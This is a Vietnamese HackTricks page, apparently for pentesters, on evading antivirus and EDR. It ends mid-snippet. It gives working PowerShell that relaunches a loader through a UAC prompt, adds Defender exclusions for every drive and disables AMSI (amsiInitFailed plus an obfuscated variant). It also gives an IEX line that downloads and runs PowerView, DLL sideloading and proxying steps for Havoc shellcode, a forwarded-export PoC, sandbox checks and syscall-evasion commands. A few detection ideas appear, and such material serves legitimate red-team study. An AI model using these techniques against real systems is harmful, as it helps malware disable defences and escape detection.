# <span class="translation-source-anchor" id="antivirus-av-bypass"></span>Vượt qua phần mềm diệt vi-rút (AV)

{{#include ../banners/hacktricks-training.md}}

**Trang này ban đầu được viết bởi** [**@m2rc_p**](https://twitter.com/m2rc_p)!

## <span class="translation-source-anchor" id="stop-defender"></span>Dừng Defender

- [defendnot](https://github.com/es3n1n/defendnot): Công cụ ngăn Windows Defender hoạt động.
- [no-defender](https://github.com/es3n1n/no-defender): Công cụ ngăn Windows Defender hoạt động bằng cách giả mạo một phần mềm diệt vi-rút khác.
- [Tắt Defender nếu bạn có quyền quản trị](basic-powershell-for-pentesters/README.md)

### <span class="translation-source-anchor" id="installer-style-uac-bait-before-tampering-with-defender"></span>Mồi nhử UAC kiểu trình cài đặt trước khi can thiệp vào Defender

Các trình tải công khai giả dạng phần mềm gian lận trong trò chơi thường được phát hành dưới dạng trình cài đặt Node.js/Nexe chưa ký số. Trước tiên, chúng **yêu cầu người dùng cấp quyền nâng cao** , rồi mới vô hiệu hóa Defender. Quy trình khá đơn giản:

1. Kiểm tra ngữ cảnh quản trị bằng `net session`. Lệnh này chỉ chạy thành công khi người gọi có quyền quản trị, vì vậy nếu thất bại thì trình tải đang chạy với tư cách người dùng thông thường.
2. Lập tức khởi chạy lại chính nó bằng động từ `RunAs` để kích hoạt lời nhắc chấp thuận UAC như dự kiến, đồng thời giữ nguyên dòng lệnh ban đầu.

```powershell
if (-not (net session 2>$null)) {
    powershell -WindowStyle Hidden -Command "Start-Process cmd.exe -Verb RunAs -WindowStyle Hidden -ArgumentList '/c ""`<path_to_loader`>""'"
    exit
}
```

Nạn nhân vốn đã tin rằng họ đang cài phần mềm “bẻ khóa”, nên thường chấp thuận lời nhắc, cấp cho phần mềm độc hại quyền cần thiết để thay đổi chính sách của Defender.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="blanket-mppreference-exclusions-for-every-drive-letter"></span>Các ngoại lệ `MpPreference` bao quát mọi ký tự ổ đĩa

Sau khi được nâng quyền, các chuỗi tấn công kiểu GachiLoader tối đa hóa những điểm mù của Defender thay vì tắt hẳn dịch vụ. Trình tải trước tiên kết thúc tiến trình giám sát giao diện đồ họa (`taskkill /F /IM SecHealthUI.exe`), rồi thêm **các ngoại lệ cực kỳ rộng** để mọi hồ sơ người dùng, thư mục hệ thống và ổ đĩa rời đều không thể được quét:

```powershell
$targets = @('C:\Users\', 'C:\ProgramData\', 'C:\Windows\')
Get-PSDrive -PSProvider FileSystem | ForEach-Object { $targets += $_.Root }
$targets | Sort-Object -Unique | ForEach-Object { Add-MpPreference -ExclusionPath $_ }
Add-MpPreference -ExclusionExtension '.sys'
```

Các nhận xét chính:

- Vòng lặp duyệt qua mọi hệ thống tệp đã gắn kết (D:\, E:\, USB, v.v.), vì vậy **bất kỳ tải trọng nào được thả ở bất cứ đâu trên ổ đĩa sau này đều sẽ bị bỏ qua**.
- Ngoại lệ cho phần mở rộng `.sys` hướng đến tương lai—kẻ tấn công giữ lại khả năng tải trình điều khiển chưa ký số về sau mà không cần tác động đến Defender lần nữa.
- Mọi thay đổi đều nằm trong `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions`, cho phép các giai đoạn tiếp theo xác nhận rằng ngoại lệ vẫn còn hiệu lực hoặc mở rộng chúng mà không cần kích hoạt lại UAC.

Vì không dịch vụ Defender nào bị dừng, các bước kiểm tra tình trạng đơn giản vẫn báo “chống vi-rút đang hoạt động”, dù tính năng kiểm tra thời gian thực không hề quét những đường dẫn đó.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="av-evasion-methodology"></span>**Phương pháp né tránh phần mềm diệt vi-rút**

Hiện nay, các phần mềm diệt vi-rút sử dụng nhiều phương pháp khác nhau để kiểm tra một tệp có độc hại hay không: phát hiện tĩnh, phân tích động và, đối với các EDR tiên tiến hơn, phân tích hành vi.

### <span class="translation-source-anchor" id="static-detection"></span>**Phát hiện tĩnh**

Phát hiện tĩnh được thực hiện bằng cách đánh dấu các chuỗi đã biết là độc hại hoặc các mảng byte trong tệp nhị phân hay tập lệnh, đồng thời trích xuất thông tin từ chính tệp đó (ví dụ: mô tả tệp, tên công ty, chữ ký số, biểu tượng, mã kiểm tra, v.v.). Điều này có nghĩa là sử dụng các công cụ công khai đã biết có thể khiến bạn dễ bị phát hiện hơn, vì chúng có thể đã được phân tích và đánh dấu là độc hại. Có một vài cách để tránh kiểu phát hiện này:

- **Mã hóa**

Nếu bạn mã hóa tệp nhị phân, AV sẽ không thể phát hiện chương trình của bạn, nhưng bạn sẽ cần một dạng trình tải nào đó để giải mã và chạy chương trình trong bộ nhớ.

- **Làm rối mã**

Đôi khi, tất cả những gì bạn cần làm là thay đổi một số chuỗi trong tệp nhị phân hoặc tập lệnh để vượt qua AV, nhưng việc này có thể tốn thời gian tùy thuộc vào nội dung bạn đang cố làm rối.

- **Công cụ tùy chỉnh**

Nếu tự phát triển công cụ, sẽ không có dấu hiệu độc hại đã biết nào, nhưng việc này tốn nhiều thời gian và công sức.

> [!TIP]
> Một cách tốt để kiểm tra khả năng phát hiện tĩnh của Windows Defender là dùng [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck). Về cơ bản, công cụ này chia tệp thành nhiều phần rồi yêu cầu Defender quét từng phần riêng lẻ; nhờ đó, nó có thể cho bạn biết chính xác những chuỗi hoặc byte nào trong tệp nhị phân bị gắn cờ.

Tôi thực sự khuyên bạn nên xem [danh sách phát trên YouTube](https://www.youtube.com/playlist?list=PLj05gPj8rk_pkb12mDe4PgYZ5qPxhGKGf) này về các phương pháp né tránh AV trong thực tế.

### <span class="translation-source-anchor" id="offline-pe-feature-tests-for-static-classifiers"></span>Kiểm tra ngoại tuyến các đặc trưng PE cho bộ phân loại tĩnh

Các byte của tải trọng đã đóng gói hoặc mã hóa chỉ là một trong những đầu vào của bộ phân loại tĩnh. EMBER2024 trích xuất các đặc trưng PE, bao gồm import, export, section, header và dữ liệu Authenticode.<sup>[[48]](#references)</sup> Trong một thử nghiệm với trình tải, việc thêm 141 import trông có vẻ lành tính đã làm giảm 93% điểm độc hại của EMBER2024, trong khi các import liên quan đến phần mềm độc hại lại làm tăng điểm này. Đây là kết quả với mô hình và các mẫu đó, không phải cách đáng tin cậy để vượt qua một sản phẩm AV/EDR cụ thể.<sup>[[50]](#references)</sup>

Khi thử nghiệm trình tải được ủy quyền, hãy giữ nguyên tải trọng và đường dẫn thực thi, thay đổi một biến bản dựng dự kiến cho mỗi biến thể, rồi so sánh điểm ngoại tuyến. Hãy kiểm tra các đặc trưng PE thu được vì một thay đổi trong bản dựng có thể ảnh hưởng đến nhiều nhóm đặc trưng.<sup>[[49]](#references)[[50]](#references)</sup> Để giữ các import dự kiến trong IAT, hãy gọi các API Win32 đã chọn từ mã có thể được thực thi. Thay đổi lựa chọn và phân bố các điểm gọi giữa các bản dựng thay vì tạo một hàm ngụy trang cố định có thể trở thành dấu hiệu nhận diện. Thử nghiệm cũng ghi nhận điểm thấp hơn khi có chữ ký mã hợp lệ, các mục export và nhiều hàm hơn làm tăng kích thước `.pdata`; chữ ký không hợp lệ ít ảnh hưởng, còn tác động của `.pdata` là nhỏ.<sup>[[50]](#references)</sup>

Gói `thrember` cung cấp chức năng trích xuất đặc trưng và các mô hình chuẩn đối sánh. Sau khi cài đặt, hãy dùng `thrember.download_models("models")` với một thư mục `models` đã có sẵn, rồi chạy bộ chấm điểm từ thư mục cha: hàm tải xuống sẽ thay đổi thư mục làm việc hiện tại. Bộ phân loại PE có thể chấm điểm một thư mục chứa các bản dựng mà không cần gửi chúng đến dịch vụ quét:<sup>[[48]](#references)</sup>

```python
from pathlib import Path
import lightgbm as lgb
import thrember

model = lgb.Booster(model_file="models/EMBER2024_PE.model")
for sample in sorted(Path("builds").glob("*.exe")):
    print(sample, thrember.predict_sample(model, sample.read_bytes()))
```

Hãy giữ cố định phiên bản mô hình và bộ trích xuất đặc trưng trong suốt quá trình so sánh. Điểm ngoại tuyến thấp hơn chỉ cho thấy phản ứng của bộ phân loại này trước tệp nhị phân đã thay đổi; điều đó không chứng minh rằng có thể né tránh phân tích hành vi, mô phỏng, hoặc mô hình khác của nhà cung cấp.<sup>[[49]](#references)[[50]](#references)</sup> Để tìm hiểu về [tính đa hình theo từng bản dựng và ngụy trang tệp nhị phân bên ngoài trong các tải trọng ảo hóa](virtualized-payload-execution.md#camouflaging-the-outer-go-executable), hãy xem mô hình thực thi riêng.

### <span class="translation-source-anchor" id="dynamic-analysis"></span>**Phân tích động**

Phân tích động là khi phần mềm diệt virus chạy tệp nhị phân của bạn trong môi trường hộp cát và theo dõi hoạt động độc hại (ví dụ: cố giải mã và đọc mật khẩu trình duyệt, tạo minidump LSASS, v.v.). Phần này có thể hơi khó xử lý hơn, nhưng dưới đây là một số cách bạn có thể dùng để né tránh môi trường hộp cát.

- **Chờ trước khi thực thi** Tùy vào cách triển khai, đây có thể là một cách rất hiệu quả để qua mặt tính năng phân tích động của phần mềm diệt virus. Phần mềm diệt virus có rất ít thời gian để quét tệp mà không làm gián đoạn công việc của người dùng, vì vậy việc chờ lâu có thể cản trở quá trình phân tích tệp nhị phân. Vấn đề là nhiều môi trường hộp cát của phần mềm diệt virus có thể bỏ qua khoảng chờ, tùy vào cách triển khai.
- **Kiểm tra tài nguyên của máy** Thông thường, môi trường hộp cát có rất ít tài nguyên để sử dụng (ví dụ: < 2GB RAM), nếu không chúng có thể làm chậm máy của người dùng. Bạn cũng có thể sáng tạo hơn ở đây, chẳng hạn như kiểm tra nhiệt độ CPU hoặc thậm chí tốc độ quạt; không phải thứ gì cũng được triển khai trong môi trường hộp cát.
- **Kiểm tra đặc thù máy** Nếu muốn nhắm đến người dùng có máy trạm tham gia miền "contoso.local", bạn có thể kiểm tra miền của máy tính để xem có trùng với miền đã chỉ định hay không; nếu không, bạn có thể khiến chương trình thoát.

Hóa ra tên máy tính trong môi trường hộp cát của Microsoft Defender là HAL9TH, vì vậy bạn có thể kiểm tra tên máy tính trong phần mềm độc hại trước khi kích hoạt; nếu tên khớp với HAL9TH, tức là bạn đang ở trong môi trường hộp cát của Defender và có thể khiến chương trình thoát.

<figure><img src="../images/image (209).png" alt=""><figcaption><p>nguồn: <a href="https://youtu.be/StSLxFbVz0M?t=1439">https://youtu.be/StSLxFbVz0M?t=1439</a></p></figcaption></figure>

Một số mẹo rất hữu ích khác từ [@mgeeky](https://twitter.com/mariuszbit) để đối phó với môi trường hộp cát

<figure><img src="../images/image (248).png" alt=""><figcaption><p><a href="https://discord.com/servers/red-team-vx-community-1012733841229746240">Discord Red Team VX</a> kênh #malware-dev</p></figcaption></figure>

Như đã nói trước đó trong bài viết này, **các công cụ công khai** sớm muộn cũng sẽ **bị phát hiện**, vậy nên bạn cần tự hỏi:

Ví dụ, nếu muốn trích xuất LSASS, **bạn có thực sự cần dùng mimikatz không**? Hay bạn có thể dùng một dự án khác ít được biết đến hơn nhưng cũng trích xuất LSASS.

Có lẽ đáp án đúng là phương án sau. Lấy mimikatz làm ví dụ, đây có lẽ là một trong những phần mềm độc hại bị phần mềm diệt virus và EDR gắn cờ nhiều nhất, nếu không muốn nói là nhiều nhất. Dù bản thân dự án này rất hay, việc dùng nó để né phần mềm diệt virus cũng là một cơn ác mộng, vì vậy hãy tìm các lựa chọn thay thế phù hợp với mục tiêu của bạn.

> [!TIP]
> Khi chỉnh sửa payload để né tránh phát hiện, hãy nhớ **tắt tính năng tự động gửi mẫu** trong Defender và, xin nhắc lại, **ĐỪNG TẢI LÊN VIRUSTOTAL** nếu mục tiêu của bạn là né tránh phát hiện về lâu dài. Nếu muốn kiểm tra xem payload của bạn có bị một phần mềm diệt virus cụ thể phát hiện hay không, hãy cài phần mềm đó trên máy ảo, thử tắt tính năng tự động gửi mẫu rồi kiểm tra tại đó cho đến khi hài lòng với kết quả.

## <span class="translation-source-anchor" id="exes-vs-dlls"></span>EXE và DLL

Bất cứ khi nào có thể, hãy luôn **ưu tiên dùng DLL để né tránh phát hiện**. Theo kinh nghiệm của tôi, tệp DLL thường **ít bị phát hiện hơn nhiều** và ít bị phân tích hơn, nên trong một số trường hợp đây là mẹo rất đơn giản để tránh bị phát hiện (tất nhiên là nếu payload của bạn có cách chạy dưới dạng DLL).

Như có thể thấy trong hình này, payload DLL từ Havoc có tỷ lệ bị phát hiện là 4/26 trên antiscan.me, trong khi payload EXE có tỷ lệ là 7/26.

<figure><img src="../images/image (1130).png" alt=""><figcaption><p>so sánh trên antiscan.me giữa payload EXE Havoc thông thường và payload DLL Havoc thông thường</p></figcaption></figure>

Giờ chúng tôi sẽ giới thiệu một số mẹo dùng với tệp DLL để hoạt động kín đáo hơn nhiều.

## <span class="translation-source-anchor" id="dll-sideloading--proxying"></span>Nạp DLL bên lề và proxy DLL

**Nạp DLL bên lề** tận dụng thứ tự tìm kiếm DLL mà trình nạp sử dụng bằng cách đặt ứng dụng mục tiêu và payload độc hại cạnh nhau.

Bạn có thể dùng [Siofra](https://github.com/Cybereason/siofra) và tập lệnh PowerShell sau để tìm các chương trình dễ bị nạp DLL bên lề:

```bash
Get-ChildItem -Path "C:\Program Files\" -Filter *.exe -Recurse -File -Name| ForEach-Object {
    $binarytoCheck = "C:\Program Files\" + $_
    C:\Users\user\Desktop\Siofra64.exe --mode file-scan --enum-dependency --dll-hijack -f $binarytoCheck
}
```

Lệnh này sẽ xuất danh sách các chương trình dễ bị DLL hijacking bên trong "C:\Program Files\\" và các tệp DLL mà chúng cố tải.

Tôi thực sự khuyên bạn **tự mình khám phá các chương trình có thể bị DLL hijacking/sideloading**; kỹ thuật này khá kín đáo nếu được thực hiện đúng cách, nhưng nếu bạn dùng các chương trình DLL sideloading đã được công khai rộng rãi, bạn có thể dễ dàng bị phát hiện.

Chỉ đặt một DLL độc hại có tên mà chương trình dự kiến tải sẽ không khiến payload của bạn được tải, vì chương trình cần một số hàm cụ thể bên trong DLL đó. Để khắc phục vấn đề này, chúng ta sẽ dùng một kỹ thuật khác gọi là **DLL Proxying/Forwarding**.

**DLL Proxying** chuyển tiếp các lệnh gọi mà chương trình thực hiện từ DLL proxy (độc hại) sang DLL gốc, nhờ đó giữ nguyên chức năng của chương trình và cho phép xử lý việc thực thi payload của bạn.

Tôi sẽ sử dụng dự án [SharpDLLProxy](https://github.com/Flangvik/SharpDllProxy) của [@flangvik](https://twitter.com/Flangvik/)

Đây là các bước tôi đã thực hiện:

```
1. Find an application vulnerable to DLL Sideloading (siofra or using Process Hacker)
2. Generate some shellcode (I used Havoc C2)
3. (Optional) Encode your shellcode using Shikata Ga Nai (https://github.com/EgeBalci/sgn)
4. Use SharpDLLProxy to create the proxy dll (.\SharpDllProxy.exe --dll .\mimeTools.dll --payload .\demon.bin)
```

Lệnh cuối cùng sẽ tạo ra 2 tệp: một mẫu mã nguồn DLL và DLL gốc đã được đổi tên.

<figure><img src="../images/sharpdllproxy.gif" alt=""><figcaption></figcaption></figure>

```
5. Create a new visual studio project (C++ DLL), paste the code generated by SharpDLLProxy (Under output_dllname/dllname_pragma.c) and compile. Now you should have a proxy dll which will load the shellcode you've specified and also forward any calls to the original DLL.
```

Đây là kết quả:

<figure><img src="../images/dll_sideloading_demo.gif" alt=""><figcaption></figcaption></figure>

Cả shellcode của chúng ta (được mã hóa bằng [SGN](https://github.com/EgeBalci/sgn)) lẫn DLL proxy đều có tỷ lệ phát hiện 0/26 trên [antiscan.me](https://antiscan.me)! Tôi cho rằng như vậy là thành công.

<figure><img src="../images/image (193).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Tôi **thực sự khuyên** bạn xem [video phát lại trên Twitch của S3cur3Th1sSh1t](https://www.twitch.tv/videos/1644171543) về DLL Sideloading và cả [video của ippsec](https://www.youtube.com/watch?v=3eROsG_WNpE) để tìm hiểu sâu hơn về những gì chúng ta đã thảo luận.

### <span class="translation-source-anchor" id="abusing-forwarded-exports-forwardsideloading"></span>Lạm dụng các bản xuất chuyển tiếp (ForwardSideLoading)

Các mô-đun PE của Windows có thể xuất các hàm thực chất là "forwarder": thay vì trỏ đến mã, mục xuất chứa một chuỗi ASCII có dạng `TargetDll.TargetFunc`. Khi bên gọi phân giải mục xuất này, bộ nạp Windows sẽ:

- Tải `TargetDll` nếu chưa được tải
- Phân giải `TargetFunc` từ mô-đun đó

Các hành vi chính cần hiểu:
- Nếu `TargetDll` là KnownDLL, nó được cung cấp từ không gian tên KnownDLLs được bảo vệ (ví dụ: ntdll, kernelbase, ole32).<sup>[[15]](#references)</sup>
- Nếu `TargetDll` không phải KnownDLL, thứ tự tìm kiếm DLL thông thường sẽ được sử dụng; thứ tự này bao gồm thư mục của mô-đun đang thực hiện việc phân giải chuyển tiếp.

Điều này tạo ra một phương thức sideloading gián tiếp: tìm một DLL đã ký có hàm được chuyển tiếp đến tên mô-đun không phải KnownDLL, rồi đặt DLL đã ký đó cùng thư mục với một DLL do kẻ tấn công kiểm soát, có tên trùng khớp chính xác với mô-đun đích được chuyển tiếp. Khi bản xuất chuyển tiếp được gọi, bộ nạp phân giải lệnh chuyển tiếp và tải DLL của bạn từ cùng thư mục, thực thi DllMain của DLL đó.<sup>[[13]](#references)</sup>

Ví dụ được quan sát trên Windows 11:

```
keyiso.dll KeyIsoSetAuditingInterface -> NCRYPTPROV.SetAuditingInterface
```

`NCRYPTPROV.dll` không phải KnownDLL, nên được phân giải theo thứ tự tìm kiếm thông thường.

PoC (sao chép và dán):
1) Sao chép DLL hệ thống đã ký vào một thư mục có quyền ghi
```
copy C:\Windows\System32\keyiso.dll C:\test\
```
2) Đặt một `NCRYPTPROV.dll` độc hại vào cùng thư mục. Chỉ cần một DllMain tối thiểu là đủ để thực thi mã; bạn không cần triển khai hàm được chuyển tiếp để kích hoạt DllMain.
```c
// x64: x86_64-w64-mingw32-gcc -shared -o NCRYPTPROV.dll ncryptprov.c
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved){
    if (reason == DLL_PROCESS_ATTACH){
        HANDLE h = CreateFileA("C\\\\test\\\\DLLMain_64_DLL_PROCESS_ATTACH.txt", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if(h!=INVALID_HANDLE_VALUE){ const char *m = "hello"; DWORD w; WriteFile(h,m,5,&w,NULL); CloseHandle(h);}        
    }
    return TRUE;
}
```
3) Kích hoạt forward bằng một LOLBin đã ký:
```
rundll32.exe C:\test\keyiso.dll, KeyIsoSetAuditingInterface
```

Hành vi quan sát được:
- rundll32 (đã ký) tải side-by-side `keyiso.dll` (đã ký)
- Khi phân giải `KeyIsoSetAuditingInterface`, trình tải đi theo forward đến `NCRYPTPROV.SetAuditingInterface`
- Sau đó, trình tải tải `NCRYPTPROV.dll` từ `C:\test` và thực thi `DllMain` của nó
- Nếu `SetAuditingInterface` chưa được triển khai, bạn sẽ chỉ nhận được lỗi "API bị thiếu" sau khi `DllMain` đã chạy

Mẹo săn tìm:
- Tập trung vào các export được forward mà mô-đun đích không phải là KnownDLL. Danh sách KnownDLL nằm tại `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`.
- Bạn có thể liệt kê các export được forward bằng những công cụ như:
```
dumpbin /exports C:\Windows\System32\keyiso.dll
# forwarders appear with a forwarder string e.g., NCRYPTPROV.SetAuditingInterface
```
- Xem danh mục forwarder của Windows 11 để tìm các ứng viên: https://hexacorn.com/d/apis_fwd.txt<sup>[[14]](#references)</sup>

Ý tưởng phát hiện/phòng thủ:
- Theo dõi các LOLBin (ví dụ: rundll32.exe) tải DLL đã ký từ các đường dẫn không thuộc hệ thống, sau đó tải các DLL không phải KnownDLL có cùng tên cơ sở từ thư mục đó
- Cảnh báo về các chuỗi tiến trình/mô-đun như: `rundll32.exe` → `keyiso.dll` không thuộc hệ thống → `NCRYPTPROV.dll` trong các đường dẫn mà người dùng có quyền ghi
- Thực thi các chính sách toàn vẹn mã (WDAC/AppLocker) và ngăn quyền ghi+thực thi trong các thư mục ứng dụng

## <span class="translation-source-anchor" id="freeze"></span>[**Đóng băng**](https://github.com/optiv/Freeze)

`Freeze is a payload toolkit for bypassing EDRs using suspended processes, direct syscalls, and alternative execution methods`

Bạn có thể dùng Freeze để tải và thực thi shellcode một cách kín đáo.

```
Git clone the Freeze repo and build it (git clone https://github.com/optiv/Freeze.git && cd Freeze && go build Freeze.go)
1. Generate some shellcode, in this case I used Havoc C2.
2. ./Freeze -I demon.bin -encrypt -O demon.exe
3. Profit, no alerts from defender
```

<figure><img src="../images/freeze_demo_hacktricks.gif" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Lẩn tránh chỉ là trò mèo vờn chuột: thứ hiệu quả hôm nay có thể bị phát hiện vào ngày mai, vì vậy đừng bao giờ chỉ dựa vào một công cụ; nếu có thể, hãy thử kết hợp nhiều kỹ thuật lẩn tránh.

## <span class="translation-source-anchor" id="directindirect-syscalls--ssn-resolution-syswhispers4"></span>Syscall trực tiếp/gián tiếp và phân giải SSN (SysWhispers4)

EDR thường đặt **hook inline ở chế độ người dùng** trên các syscall stub của `ntdll.dll`. Để vượt qua các hook đó, bạn có thể tạo syscall stub **trực tiếp** hoặc **gián tiếp** để nạp đúng **SSN** (Số dịch vụ hệ thống) và chuyển sang chế độ nhân mà không thực thi điểm vào export đã bị hook.<sup>[[32]](#references)</sup>

**Các tùy chọn gọi:**
- **Trực tiếp (nhúng)**: phát lệnh `syscall`/`sysenter`/`SVC #0` trong stub được tạo (không gọi đến export của `ntdll`).
- **Gián tiếp**: nhảy vào một gadget `syscall` hiện có bên trong `ntdll` để lần chuyển sang nhân có vẻ bắt nguồn từ `ntdll` (hữu ích cho việc né tránh bằng heuristic); **gián tiếp ngẫu nhiên hóa** chọn một gadget từ nhóm cho mỗi lần gọi.
- **Dò tìm egg**: tránh nhúng chuỗi opcode tĩnh `0F 05` trên đĩa; phân giải một chuỗi syscall trong thời gian chạy.

**Chiến lược phân giải SSN chống hook:**
- **FreshyCalls (sắp xếp theo VA)**: suy luận SSN bằng cách sắp xếp các syscall stub theo địa chỉ ảo thay vì đọc byte của stub.
- **SyscallsFromDisk**: ánh xạ một `\KnownDlls\ntdll.dll` sạch, đọc SSN từ `.text` của tệp đó, rồi hủy ánh xạ (vượt qua mọi hook trong bộ nhớ).
- **RecycledGate**: kết hợp suy luận SSN theo thứ tự VA với xác thực opcode khi stub sạch; nếu bị hook thì chuyển sang suy luận theo VA.
- **Điểm ngắt phần cứng**: đặt DR0 tại lệnh `syscall` và dùng VEH để lấy SSN từ `EAX` trong lúc chạy, không cần phân tích byte đã bị hook.

Ví dụ sử dụng SysWhispers4:
```bash
# Indirect syscalls + hook-resistant resolution
python syswhispers.py --preset injection --method indirect --resolve recycled

# Resolve SSNs from a clean on-disk ntdll
python syswhispers.py --preset injection --method indirect --resolve from_disk --unhook-ntdll

# Hardware breakpoint SSN extraction
python syswhispers.py --functions NtAllocateVirtualMemory,NtCreateThreadEx --resolve hw_breakpoint
```

Khi phân tích các syscall export x64 sạch trong `ntdll` để tìm SSN, hãy chấp nhận cả `4C 8B D1 B8` (`mov r10, rcx; mov eax, imm32`) lẫn chuỗi tương tự có thêm tiền tố `F3 0F 1E FA` (`endbr64`). Trường hợp sau là stub có tiền tố CET: trình phân tích giả định SSN luôn nằm ở một độ lệch cố định sẽ không nhận diện được nó. Nếu quá trình khởi tạo syscall gián tiếp thất bại và loader chuyển sang dùng `GetProcAddress`, các lệnh gọi thông qua những export đó có thể lại gặp hook ở chế độ người dùng.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="alternate-syscall-exports-in-tprtdlldll"></span>Các syscall export thay thế trong `tprtdll.dll`

Dự án cho biết `tprtdll.dll` là DLL do Microsoft ký, có mặt trong `C:\Windows\System32\` trên Windows 11 bản dựng 26100 trở lên. Tệp này có các địa chỉ mã riêng biệt với `ntdll.dll`, vì vậy hook chỉ vá điểm vào syscall trong `ntdll` sẽ không vá stub tương ứng trong `tprtdll`. Khác với các phương pháp phân giải SSN ở trên, cách này tải `tprtdll.dll` và gọi trực tiếp một export `Nt*` hoặc `Zw*` khả dụng thông qua `GetProcAddress`. Hãy kiểm tra DLL và các export cần thiết có tồn tại hay không, đồng thời sử dụng nguyên mẫu hàm NT phù hợp.<sup>[[55]](#references)</sup>

PoC tự tiêm dùng `tprtdll!NtAllocateVirtualMemoryEx` để cấp phát bộ nhớ RW, sao chép byte bằng `memcpy`, chuyển vùng nhớ thành RX bằng `tprtdll!ZwProtectVirtualMemory`, và tạo một luồng bằng `tprtdll!RtlCreateUserThread`.<sup>[[56]](#references)</sup> Biến thể liên tiến trình cần một handle tiến trình đích có thể truy cập và dùng `WriteProcessMemory` để sao chép.<sup>[[57]](#references)</sup> Danh mục export của dự án không có `NtOpenProcess`, `NtWriteVirtualMemory` và `NtCreateThreadEx`, vì vậy không phải mọi thao tác tiêm đều có thể dùng export thay thế.<sup>[[55]](#references)</sup>

PoC không chứng minh rằng `RtlCreateUserThread` là một syscall stub trực tiếp hoặc các lệnh gọi nội bộ của nó tránh được hook `ntdll` chỉ vì export được phân giải từ `tprtdll`.<sup>[[56]](#references)</sup> Ví dụ liên tiến trình cũng nhúng địa chỉ `WinExec` và `ExitThread` được phân giải trong tiến trình tiêm; các địa chỉ đó phải hợp lệ trong tiến trình đích thì payload của ví dụ mới hoạt động.<sup>[[57]](#references)</sup>

Cách này chỉ vượt qua các hook giới hạn ở những export `ntdll` tương ứng; nó không che giấu syscall khỏi hoạt động giám sát ở cấp kernel.<sup>[[55]](#references)</sup> Để xem một phương thức tiêm khác tránh ghi từ xa và tạo luồng mới, hãy xem [Chiếm quyền luồng đang chờ bằng cách gọi tên luồng](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="amsi-anti-malware-scan-interface"></span>AMSI (Giao diện quét chống phần mềm độc hại)

AMSI được tạo ra để ngăn chặn "[phần mềm độc hại không cần tệp](https://en.wikipedia.org/wiki/Fileless_malware)". Ban đầu, các chương trình diệt vi-rút chỉ có thể quét **các tệp trên đĩa**, vì vậy nếu bạn có thể thực thi payload **trực tiếp trong bộ nhớ**, chương trình diệt vi-rút sẽ không thể làm gì để ngăn chặn vì không có đủ khả năng quan sát.

Tính năng AMSI được tích hợp vào các thành phần Windows sau.

- Kiểm soát Tài khoản Người dùng (UAC) (nâng quyền khi cài đặt EXE, COM, MSI hoặc ActiveX)
- PowerShell (tập lệnh, sử dụng tương tác và đánh giá mã động)
- Windows Script Host (wscript.exe và cscript.exe)
- JavaScript và VBScript
- Macro VBA trong Office

Tính năng này cho phép các giải pháp chống vi-rút kiểm tra hành vi của tập lệnh bằng cách hiển thị nội dung tập lệnh ở dạng không được mã hóa và không bị làm rối.

Chạy `IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')` sẽ tạo cảnh báo sau trong Windows Defender.

<figure><img src="../images/image (1135).png" alt=""><figcaption></figcaption></figure>

Hãy lưu ý cách chương trình thêm tiền tố `amsi:`, sau đó là đường dẫn đến tệp thực thi chạy tập lệnh; trong trường hợp này là powershell.exe

Chúng tôi không thả bất kỳ tệp nào xuống ổ đĩa, nhưng vẫn bị phát hiện trong bộ nhớ do AMSI.

Hơn nữa, bắt đầu từ **.NET 4.8**, mã C# cũng được chạy qua AMSI. Điều này thậm chí còn ảnh hưởng đến việc dùng `Assembly.Load(byte[])` để tải mã thực thi trong bộ nhớ. Đó là lý do nên dùng các phiên bản .NET thấp hơn (như 4.7.2 trở xuống) để thực thi trong bộ nhớ nếu bạn muốn né tránh AMSI.

Có một vài cách để vượt qua AMSI:

- **Làm rối mã**

Vì AMSI chủ yếu dựa vào phát hiện tĩnh, nên việc sửa đổi các tập lệnh bạn định tải có thể là một cách hữu hiệu để né tránh phát hiện.

Tuy nhiên, AMSI có khả năng khử làm rối các tập lệnh ngay cả khi chúng có nhiều lớp, vì vậy làm rối mã có thể không phải lựa chọn tốt, tùy thuộc vào cách thực hiện. Điều này khiến việc né tránh không hề đơn giản. Tuy vậy, đôi khi bạn chỉ cần đổi tên một vài biến là ổn; điều này phụ thuộc vào mức độ một nội dung nào đó đã bị gắn cờ.

- **Vượt qua AMSI**

Vì AMSI được triển khai bằng cách tải một DLL vào tiến trình powershell (cũng như cscript.exe, wscript.exe, v.v.), nên có thể dễ dàng can thiệp vào nó ngay cả khi chạy với tư cách người dùng không có đặc quyền. Do lỗ hổng này trong cách triển khai AMSI, các nhà nghiên cứu đã tìm ra nhiều cách để né tránh hoạt động quét của AMSI.

**Buộc xảy ra lỗi**

Buộc quá trình khởi tạo AMSI thất bại (amsiInitFailed) sẽ khiến tiến trình hiện tại không khởi chạy hoạt động quét nào. Cách này ban đầu được tiết lộ bởi [Matt Graeber](https://twitter.com/mattifestation), và Microsoft đã phát triển một chữ ký để ngăn việc sử dụng rộng rãi hơn.

```bash
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

Chỉ cần một dòng mã powershell là đủ để khiến AMSI không thể sử dụng trong tiến trình powershell hiện tại. Tất nhiên, chính dòng lệnh này đã bị AMSI gắn cờ, nên cần sửa đổi một chút mới có thể dùng kỹ thuật này.

Đây là một cách vượt qua AMSI đã chỉnh sửa mà tôi lấy từ [đoạn mã Github Gist này](https://gist.github.com/r00t-3xp10it/a0c6a368769eec3d3255d4814802b5db).

```bash
Try{#Ams1 bypass technic nº 2
      $Xdatabase = 'Utils';$Homedrive = 'si'
      $ComponentDeviceId = "N`onP" + "ubl`ic" -join ''
